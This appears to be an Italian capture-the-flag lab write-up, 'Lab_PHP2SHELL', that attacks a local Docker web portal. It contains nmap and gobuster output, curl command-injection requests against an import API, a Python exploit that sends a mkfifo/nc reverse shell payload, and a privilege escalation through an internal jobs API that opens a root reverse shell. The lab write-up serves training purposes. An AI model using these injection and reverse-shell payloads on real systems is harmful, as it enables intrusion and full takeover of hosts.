### WriteUp Lab_PHP2SHELL -  conplete
___

- [x] *Port Scanning `nmap`*
- [x] *Enumerazione WebAppp (port 80) con `Gobuster`*
- [x] *Enumerazione api con il comando `curl`*
- [x] *Sfruttamento falla nella api in http://<IP>/api/v1/import scooperto con gobuster*
- [x] *Scriviamo un exploit in `python` e proviamo a sfruttare la falla trovata*
- [x] *Enumerazione api internal in `http://127.0.0.1:8081/api/internal/jobs`*


<details><summary>✴️ Nmap Resuults (Click to expand)</summary>

```lua
❯ nmap -p- -sS  --min-rate 5000 -vv -n -Pn 172.18.0.2

Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may be slower.
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-22 01:26 +0100
Initiating ARP Ping Scan at 01:26
Scanning 172.18.0.2 [1 port]
Completed ARP Ping Scan at 01:26, 0.04s elapsed (1 total hosts)
Initiating SYN Stealth Scan at 01:26
Scanning 172.18.0.2 [65535 ports]
Discovered open port 22/tcp on 172.18.0.2
Discovered open port 80/tcp on 172.18.0.2
Completed SYN Stealth Scan at 01:26, 0.84s elapsed (65535 total ports)
Nmap scan report for 172.18.0.2
Host is up, received arp-response (0.0000070s latency).
Scanned at 2026-12-22 01:26:39 CET for 0s
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
MAC Address: E6:02:B7:07:ED:9B (Unknown)

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 0.99 seconds
           Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)



❯ nmap -sCV -p80,22 172.18.0.2 

Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-22 01:27 +0100
Nmap scan report for 172.18.0.2
Host is up (0.000029s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
| ssh-hostkey: 
|   256 79:39:f9:95:ea:a8:17:a7:9a:7b:54:2a:bb:f1:5e:18 (ECDSA)
|_  256 85:be:9f:ce:3c:5c:16:01:bc:ae:b9:87:9f:26:92:32 (ED25519)
80/tcp open  http    Apache httpd 2.4.72 ((Debian))
|_http-title: Northstar Operations Portal
|_http-server-header: Apache/2.4.72 (Debian)
MAC Address: E6:02:B7:07:ED:9B (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.99 seconds
```
</details>

<details><summary>✴️(Click to expand) Goobaster results</summary>

```lua

❯ gobuster dir -u "http://172.18.0.2/" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  -t 50 --no-error -x php,html -o gb_scan
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.18.0.2/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php,html
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
data                 (Status: 403) [Size: 315]
assets               (Status: 301) [Size: 349] [--> http://172.18.0.2/assets/]
storage              (Status: 301) [Size: 350] [--> http://172.18.0.2/storage/]
api                  (Status: 301) [Size: 346] [--> http://172.18.0.2/api/]
index.php            (Status: 200) [Size: 3685]
server-status        (Status: 403) [Size: 315]
Progress: 661674 / 661674 (100.00%)
===============================================================
Finished
===============================================================
```
</details>

<details><summary>✴️ Curl Command results (Click to expand)</summary>

```lua
curl -i -X POST http://172.18.0.2/api/v1/import --data-urlencode "source=test" --data-urlencode "formatter=id;" 

HTTP/1.1 200 OK
Date: Mon, 21 Dec 2026 18:57:55 GMT
Server: Apache/2.4.72 (Debian)
X-Portal-Version: 2.5
Content-Length: 89
Content-Type: application/json

{"status":"processed","output":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"}


curl -i -X POST http://172.18.0.2/api/v1/import --data-urlencode "source=test" --data-urlencode "formatter=id;ls -l;"

HTTP/1.1 200 OK
Date: Mon, 21 Dec 2026 19:01:43 GMT
Server: Apache/2.4.72 (Debian)
X-Portal-Version: 2.5
Content-Length: 158
Content-Type: application/json

{"status":"processed","output":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\ntotal 4\n-rw-r--r-- 1 www-data www-data 904 Dec 20 15:26 router.php\n"}
```
</details>


<details><summary>✴️Exploit code (Click to  expand)</summary>

```python

#!/usr/bin/env python3

import requests
import signal
import sys
from termcolor import colored

# Gòlobal
main_url = 'http://172.18.0.2/api/v1/import'
data = {
        "source": "test",
        "formatter": 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 172.18.00.1 4444 >/tmp/f;'
        }

header = {

        "Content-Type": "application/x-www-form-urlencoded"
        }

# Deef hadler func to ctrl+c interrupt signal
def handler(sig, fra):
    print(colored("\n\n\t[i] Ctrl+c releved, stop programming\n","red"))
    sys.exit(1)
signal.signal(signal.SIGINT, handler)


def attack():
    print(colored("\n\n\t[s] Start to attack", "green"))
    r = requests.post(
            main_url,
            data=data,
            headers=header,
            timeout=10
            )

    print(colored(f"\nStatus_code:{r.status_code}", "yellow"))
    print(colored(f"\nresponce attack:{r.text}", "green"))
    with open("result.json", "w") as w:
        w.write(r.text)

if __name__ == '__main__':
    try:
        attack()
    except Exception as e:
        print(colored(f"Type Error:{e}", "red", attrs=["bold"]))
```
</details>


<details><summary>✴️Privilege escalation commands</summary>

```lua

curl -s -X POST http://127.0.0.1:8081/api/internal/jobs \
 -H 'Content-Type: application/json' \
 --data '{"id":"report-root-test","action":"publish","name":"report-root-test","content":"echo \"ROOT_CHAIN_OK UID=$(id -u)\" > /tmp/report-root-chain"}'

cat /tmp/report-root-chain 
    ROOT_CHAIN_OK UID=0


curl -s -X POST http://127.0.0.1:8081/api/internal/jobs \
  -H 'Content-Type: application/json' \
  --data '{"id":"root-shell","action":"publish","name":"root-shell","content":"rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 172.18.0.1 6666 > /tmp/f"}'

❯ nc -lvnp 6666
listening on [any] 6666 ...
connect to [172.18.0.1] from (UNKNOWN) [172.18.0.2] 38256
sh: 0: can't access tty; job control turned off
# whoami
root
#
```
</details>

[WriteUp lab_PHP2SHELL demostration on my youtube channel](https://www.youtube.com/@jx82](https://www.youtube.com/watch?v=hY1AE50EC3U)

[se il laboratorio ti e piaciuto lascia una stella nel repository](https://github.com/JX82-2-web/Cybersecurity_lab)

